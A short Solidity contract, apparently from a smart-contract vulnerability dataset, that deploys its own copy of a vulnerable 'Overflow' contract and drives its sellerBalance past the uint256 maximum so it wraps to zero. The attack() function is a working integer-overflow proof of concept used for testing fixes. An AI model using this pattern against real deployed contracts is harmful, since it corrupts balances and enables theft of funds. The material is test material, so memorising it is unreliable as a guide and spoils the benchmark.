pragma solidity ^0.4.24;

import "../dataset/arithmetic/integer_overflow_1.sol";

contract OverflowAttacker {
    Overflow public target;

    constructor() public {
        target = new Overflow();
    }

    // Trigger an arithmetic overflow on the victim's sellerBalance.
    // On the vulnerable contract this wraps around silently (no revert).
    // On a fixed contract (safe add with require) this reverts.
    function attack() public {
        target.add(2**256 - 1); // sellerBalance = MAX
        target.add(1);          // overflow -> wraps to 0 on vulnerable, reverts on fixed
    }

    // Sanity helper mirroring the honest path.
    function honest(uint value) public {
        target.add(value);
    }
}
